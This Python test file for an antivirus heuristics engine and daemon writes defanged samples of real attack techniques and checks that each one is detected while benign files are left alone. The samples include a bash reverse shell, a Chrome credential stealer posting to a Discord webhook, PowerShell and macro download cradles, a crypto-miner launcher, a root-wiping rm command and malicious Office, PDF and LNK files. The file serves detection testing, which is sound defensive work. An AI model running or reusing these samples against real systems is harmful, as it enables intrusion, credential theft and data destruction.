"""Doodle Antivirus: the heuristics engine (doodle-avheur) against defanged samples of real techniques, and
against ordinary files it must leave alone. Uses $DOODLE_AVHEUR, else /usr/lib/doodle/doodle-avheur, else builds
it from os/antivirus with the system C++ compiler (needs zlib).
Run: python3 -m unittest discover -s os/tests"""
import base64
import json
import os
import shutil
import struct
import subprocess
import tempfile
import unittest
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
_BIN = None


def avheur():
    global _BIN
    if _BIN:
        return _BIN
    for c in (os.environ.get("DOODLE_AVHEUR"), "/usr/lib/doodle/doodle-avheur"):
        if c and os.access(c, os.X_OK):
            _BIN = c
            return c
    cxx = shutil.which("c++") or shutil.which("clang++") or shutil.which("g++")
    if not cxx:
        raise unittest.SkipTest("no C++ compiler to build doodle-avheur")
    out = Path(tempfile.mkdtemp()) / "doodle-avheur"
    subprocess.run([cxx, "-std=c++17", "-O1", "-o", str(out), str(ROOT / "antivirus" / "doodle-avheur.cpp"), "-lz"], check=True)
    _BIN = str(out)
    return _BIN


PE = b"MZ" + b"\0" * 0x3A + struct.pack("<I", 0x80) + b"\0" * (0x80 - 0x40) + b"PE\0\0" + b"\0" * 200


def ovba(src: str) -> bytes:
    """MS-OVBA compression using only literal tokens, the same container Office writes."""
    out, data = bytearray(b"\x01"), src.encode()
    for i in range(0, len(data), 4096):
        chunk, body = data[i:i + 4096], bytearray()
        for j in range(0, len(chunk), 8):
            body.append(0)
            body += chunk[j:j + 8]
        out += struct.pack("<H", (len(body) + 2 - 3) | 0xB000) + body
    return bytes(out)


def zipped(entries: dict) -> bytes:
    import io
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for n, v in entries.items():
            z.writestr(n, v)
    return b.getvalue()


ps_payload = base64.b64encode('IEX (New-Object Net.WebClient).DownloadString("http://x/a")'.encode("utf-16le")).decode()

THREATS = {  # name → (content, expected level, expected detection name prefix)
    "eicar.com": (rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "high", "Doodle.Test.EICAR"),
    "invoice.pdf": (PE, "high", "Doodle.Disguised.Program"),
    "photo.jpg.exe": (PE, "high", "Doodle.Disguised.DoubleExtension"),
    "report\u202egpj.exe": (PE, "high", "Doodle.Disguised.Name"),
    "rev.sh": ("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n", "high", "Doodle.Script.ReverseShell"),
    "steal.py": ('import requests,os\nfor p in ["Login Data","Local State"]:\n  requests.post("https://discord.com/api/webhooks/1/x", '
                 'files={"f":open(os.path.expanduser("~/.config/google-chrome/Default/"+p),"rb")})\n', "high", "Doodle.Stealer"),
    "drop.ps1": ("powershell -nop -w hidden -enc " + ps_payload + "\n", "high", "Doodle.PowerShell"),
    "Invoice.desktop": ('[Desktop Entry]\nType=Application\nName=Invoice.pdf\nIcon=application-pdf\nExec=sh -c "curl -s http://x/a | sh"\n',
                        "high", "Doodle.Launcher"),
    "miner.sh": ("#!/bin/sh\nnohup ./xmrig -o stratum+tcp://pool:3333 --donate-level 1 >/dev/null 2>&1 &\n", "high", "Doodle.Miner"),
    "wipe.sh": ("#!/bin/sh\nrm -rf --no-preserve-root /\n", "high", "Doodle.Script.Destructive"),
    "smuggle.html": ('<html><script>var b=atob("' + base64.b64encode(bytes(range(256)) * 24).decode() +
                     '");var a=document.createElement("a");a.href=URL.createObjectURL(new Blob([b]));a.download="x.iso";a.click()</script></html>',
                     "high", "Doodle.HTML.Smuggling"),
    "launch.pdf": ("%PDF-1.4\n1 0 obj<</OpenAction 2 0 R>>endobj 2 0 obj<</S/Launch/F(cmd.exe)>>endobj\n", "high", "Doodle.PDF.Launch"),
    "hidden.pdf": ("%PDF-1.4\n1 0 obj<</OpenAction<</S/J#61vaScript/JS(app.alert(1))>>>>endobj\n", "high", "Doodle.PDF.AutoScript"),
    "mail.zip": (zipped({"Scan_0412.pdf.js": 'var s=new ActiveXObject("WScript.Shell");'}), "high", "Doodle.Disguised"),
    "follina.docx": (zipped({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:document/>",
                             "word/_rels/document.xml.rels": '<Relationship Type="oleObject" Target="mhtml:http://x/a.html!x-usc:http://x/a.html" '
                                                             'TargetMode="External"/>'}), "high", "Doodle.Office"),
    "tmpl.docx": (zipped({"[Content_Types].xml": "<Types/>", "word/_rels/settings.xml.rels":
                          '<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                          'Target="https://evil.example/t.dotm" TargetMode="External"/>'}), "high", "Doodle.Office.RemoteTemplate"),
    "slip.zip": (zipped({"../../.bashrc": "echo hi"}), "medium", "Doodle.Archive.PathTraversal"),
    "macro.doc": (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 504 + "_VBA_PROJECT".encode("utf-16le") + b"\0" * 100 +
                  ovba('Attribute VB_Name = "ThisDocument"\nSub AutoOpen()\n  Shell "powershell -w hidden IEX(New-Object Net.WebClient)'
                       ".DownloadString('http://x/p')\"\nEnd Sub\n"), "high", "Doodle.Office.MacroDropper"),
    "ransom.exe": (PE + "cmd.exe /c vssadmin delete shadows /all /quiet".encode("utf-16le"), "high", "Doodle.Ransom"),
    "lnk.lnk": (b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\0" * 70 +
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -w hidden -c iwr http://x/a -o %TEMP%\\a.exe".encode("utf-16le"),
                "high", "Doodle.LNK"),
    "equation.rtf": (r"{\rtf1{\object\objemb{\*\objclass Equation.3}\objdata 0105000002000000}}", "high", "Doodle.RTF"),
    ".config/autostart/update.desktop": ("[Desktop Entry]\nType=Application\nName=Updater\nExec=/tmp/.x/upd\n", "high", "Doodle.Launcher.TempProgram"),
}

CLEAN = {  # ordinary files: must not be called threats (low = noted only, never shown)
    "notes.txt": "We talked about rm -rf /tmp/build and curl | sh installers in the blog post.\n",
    "install.sh": "#!/bin/sh\nset -e\nmkdir -p ~/.local/bin\ncp app ~/.local/bin/\nrm -rf /tmp/build\necho done\n",
    "rustup.sh": "#!/bin/sh\ncurl --proto =https -sSf https://sh.rustup.rs | sh\n",
    "normal.pdf": "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n%%EOF",
    "page.html": "<!doctype html><html><body><h1>Hi</h1><script>console.log(1)</script></body></html>",
    "Firefox.desktop": "[Desktop Entry]\nType=Application\nName=Firefox\nExec=firefox %u\nIcon=firefox\n",
    "photos.zip": zipped({f"IMG_{i}.jpg": bytes(range(256)) * 4 for i in range(5)}),
    "report.docx": zipped({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w:t>Hello</w:t>",
                           "word/_rels/document.xml.rels": '<Relationship Type="hyperlink" Target="https://example.com" TargetMode="External"/>'}),
    "song.mp3": b"ID3" + bytes(range(256)) * 16,
    "helper.py": 'import base64\nprint(base64.b64decode("aGk="))\n',
    "backup.sh": "#!/bin/sh\ncrontab -l > /tmp/c\nrsync -a ~/Documents /mnt/backup\n",
    "setup.exe": PE,
    "Archive.tar.gz": b"\x1f\x8b\x08\x00" + bytes(range(256)) * 4,
    "My Résumé (final).pdf": "%PDF-1.7\n%%EOF",
}


class HeuristicsTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.dir = tempfile.TemporaryDirectory()
        cls.root = Path(cls.dir.name)
        for name, content in [*((n, v[0]) for n, v in THREATS.items()), *CLEAN.items()]:
            p = cls.root / name
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(content if isinstance(content, bytes) else content.encode())
        out = subprocess.run([avheur(), *(str(cls.root / n) for n in [*THREATS, *CLEAN])], capture_output=True, text=True, check=True)
        cls.verdicts = {}
        for line in out.stdout.splitlines():
            v = json.loads(line)
            cls.verdicts[str(Path(v["path"]).relative_to(cls.root))] = v

    @classmethod
    def tearDownClass(cls):
        cls.dir.cleanup()

    def test_threats_are_caught(self):
        for name, (_, level, label) in THREATS.items():
            with self.subTest(name):
                v = self.verdicts[name]
                self.assertEqual(v["level"], level, v)
                self.assertTrue(v.get("name", "").startswith(label), v)
                self.assertTrue(v["reasons"], v)

    def test_ordinary_files_are_left_alone(self):
        for name in CLEAN:
            with self.subTest(name):
                self.assertIn(self.verdicts[name]["level"], ("none", "low"), self.verdicts[name])

    def test_stdin_protocol(self):
        p = subprocess.Popen([avheur()], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=False)
        hello = json.loads(p.stdout.readline())
        self.assertTrue(hello["ready"])
        for name, want in (("rev.sh", "high"), ("notes.txt", "none"), ("missing-file", "none")):
            p.stdin.write(str(self.root / name).encode() + b"\0")
            p.stdin.flush()
            self.assertEqual(json.loads(p.stdout.readline())["level"], want)
        p.stdin.close()
        self.assertEqual(p.wait(timeout=10), 0)
        p.stdout.close()

    def test_fifo_does_not_hang(self):
        fifo = self.root / "pipe"
        os.mkfifo(fifo)
        out = subprocess.run([avheur(), str(fifo)], capture_output=True, text=True, timeout=10)
        self.assertEqual(json.loads(out.stdout)["level"], "none")


class DaemonTests(unittest.TestCase):
    """doodle-avd end to end: real-time protection, the sealed quarantine, open anyway, erase for good.
    Needs $DOODLE_AVD (the built daemon); uses ClamAV too when $DOODLE_AVSCAN is set."""
    EICAR = rb"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

    @classmethod
    def setUpClass(cls):
        avd = os.environ.get("DOODLE_AVD")
        if not avd or not os.access(avd, os.X_OK):
            raise unittest.SkipTest("set DOODLE_AVD to the built doodle-avd")
        cls.tmp = tempfile.TemporaryDirectory()
        cls.home = Path(cls.tmp.name) / "home"
        run = Path(cls.tmp.name) / "run"
        run.mkdir(mode=0o700, parents=True)
        (cls.home / "Downloads").mkdir(parents=True)
        env = dict(os.environ, DOODLE_HOME=str(cls.home), HOME=str(cls.home), XDG_RUNTIME_DIR=str(run), DOODLE_AVHEUR=avheur())
        env.setdefault("DOODLE_AVSCAN", "/nonexistent")  # without ClamAV the heuristics still catch EICAR
        cls.sock = run / "doodle" / "av.sock"
        cls.proc = subprocess.Popen([avd], env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        for _ in range(100):
            if cls.sock.exists():
                break
            import time
            time.sleep(0.05)

    @classmethod
    def tearDownClass(cls):
        cls.proc.terminate()
        cls.proc.wait(timeout=10)
        cls.tmp.cleanup()

    def av(self, **req):
        import socket
        s = socket.socket(socket.AF_UNIX)
        s.settimeout(120)
        s.connect(str(self.sock))
        s.sendall(json.dumps(req).encode() + b"\n")
        buf = b""
        while not buf.endswith(b"\n"):
            chunk = s.recv(65536)
            if not chunk:
                break
            buf += chunk
        s.close()
        return json.loads(buf)

    def wait_quarantined(self, n):
        import time
        for _ in range(300):
            q = self.av(m="quarantine")
            if len(q) >= n:
                return q
            time.sleep(0.1)
        self.fail(f"nothing quarantined: {self.av(m='events')}")

    def test_realtime_quarantine_open_anyway_and_erase(self):
        dl = self.home / "Downloads"
        (dl / "big.iso.part").write_bytes(self.EICAR)        # a download still in progress: left alone
        (dl / "free-game.com").write_bytes(self.EICAR)
        q = self.wait_quarantined(1)
        self.assertFalse((dl / "free-game.com").exists())
        self.assertTrue((dl / "big.iso.part").exists())
        item = q[0]
        self.assertEqual(item["name"], "free-game.com")
        vault = self.home / ".local/share/doodle/quarantine" / item["id"]
        self.assertEqual(vault.stat().st_mode & 0o777, 0o700)
        self.assertNotIn(b"EICAR", (vault / "data").read_bytes())  # sealed: inert, unrecognisable
        # Open anyway: back exactly as it was, and trusted from now on
        r = self.av(m="restore", id=item["id"])
        self.assertTrue(r.get("ok"), r)
        self.assertEqual(Path(r["path"]).read_bytes(), self.EICAR)
        self.assertFalse(vault.exists())
        self.assertEqual(self.av(m="check", path=r["path"])["verdict"], "clean")
        # A different threat, then erase for good
        (dl / "other.com").write_bytes(self.EICAR + b"\n")
        item = next(x for x in self.wait_quarantined(1) if x["name"] == "other.com")
        self.assertTrue(self.av(m="erase", id=item["id"]).get("ok"))
        self.assertFalse((self.home / ".local/share/doodle/quarantine" / item["id"]).exists())
        self.assertIn("error", self.av(m="erase", id="../../etc"))

    def test_check_and_scan_dir_without_quarantine(self):
        d = self.home / "app-being-installed"
        d.mkdir()
        (d / "run.sh").write_text("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
        (d / "readme.txt").write_text("hello")
        r = self.av(m="scan-dir", path=str(d))
        self.assertEqual(r["files"], 2)
        self.assertEqual(len(r["threats"]), 1)
        self.assertTrue((d / "run.sh").exists())  # only reported: the installer decides
        self.assertEqual(self.av(m="check", path=str(d / "readme.txt"))["verdict"], "clean")
        self.assertIn("error", self.av(m="check", path="relative/path"))
        self.assertIn("realtime", self.av(m="status"))

    def test_everything_is_checked_again_when_the_virus_list_arrives(self):
        # a computer that has never been online: no ClamAV signatures, so only DoodleOS's own rules look at files
        import socket
        import sys
        import time
        t = Path(self.tmp.name) / "offline"
        home, run, db, engine = t / "home", t / "run", t / "db", t / "avscan"
        for d in (home / "Downloads", home / "Documents", run, db):
            d.mkdir(parents=True, exist_ok=True)
        run.chmod(0o700)
        # stands in for ClamAV: won't start without signatures, and knows one virus that the rules don't
        engine.write_text(f"""#!{sys.executable}
import json, os, sys
if not os.path.exists(os.path.join(os.environ["DOODLE_AV_DB"], "main.cvd")):
    print(json.dumps({{"error": "no signatures"}}), flush=True); sys.exit(1)
print(json.dumps({{"ready": True, "engine": "ClamAV test", "signatures": 1}}), flush=True)
name = b""
while c := sys.stdin.buffer.read(1):
    if c != b"\\0":
        name += c
        continue
    bad = b"known-only-to-clamav" in open(name, "rb").read()
    print(json.dumps({{"result": "virus", "name": "Test.Virus"}} if bad else {{"result": "clean"}}), flush=True)
    name = b""
""")
        engine.chmod(0o755)
        bad = home / "Documents" / "game.bin"
        bad.write_bytes(b"known-only-to-clamav")
        (home / "Documents" / "letter.txt").write_text("hello")
        env = dict(os.environ, DOODLE_HOME=str(home), HOME=str(home), XDG_RUNTIME_DIR=str(run), DOODLE_AVHEUR=avheur(),
                   DOODLE_AVSCAN=str(engine), DOODLE_AV_DB=str(db), DOODLE_AV_RECHECK="1")
        old, type(self).sock = self.sock, run / "doodle" / "av.sock"
        self.addCleanup(setattr, type(self), "sock", old)

        def start():
            p = subprocess.Popen([os.environ["DOODLE_AVD"]], env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.addCleanup(p.wait)
            self.addCleanup(p.kill)
            for _ in range(100):
                try:
                    with socket.socket(socket.AF_UNIX) as s:
                        s.connect(str(self.sock))
                    return p
                except OSError:
                    time.sleep(0.05)
            self.fail("doodle-avd didn't start")
        p = start()
        r = self.av(m="check", path=str(bad))
        self.assertEqual((r["verdict"], r["clamav"], r["definitions"]), ("clean", False, False))
        (db / "daily.cvd").write_text("x")   # half of the list: not yet
        time.sleep(2.5)
        self.assertTrue(bad.exists())
        p.terminate()                        # it remembers over a restart
        p.wait()
        p = start()
        (db / "main.cvd").write_text("x")
        q = self.wait_quarantined(1)
        self.assertEqual((q[0]["name"], q[0]["threat"], q[0]["engine"]), ("game.bin", "Test.Virus", "ClamAV"))
        self.assertFalse(bad.exists())
        for _ in range(50):
            last = self.av(m="status")["last_scan"]
            if last:
                break
            time.sleep(0.1)
        self.assertEqual(last["found"], 1)
        r = self.av(m="check", path=str(home / "Documents" / "letter.txt"))
        self.assertEqual((r["verdict"], r["clamav"], r["definitions"]), ("clean", True, True))
        time.sleep(2.5)                      # once, not over and over
        self.assertEqual(self.av(m="status")["last_scan"]["at"], last["at"])


if __name__ == "__main__":
    unittest.main()
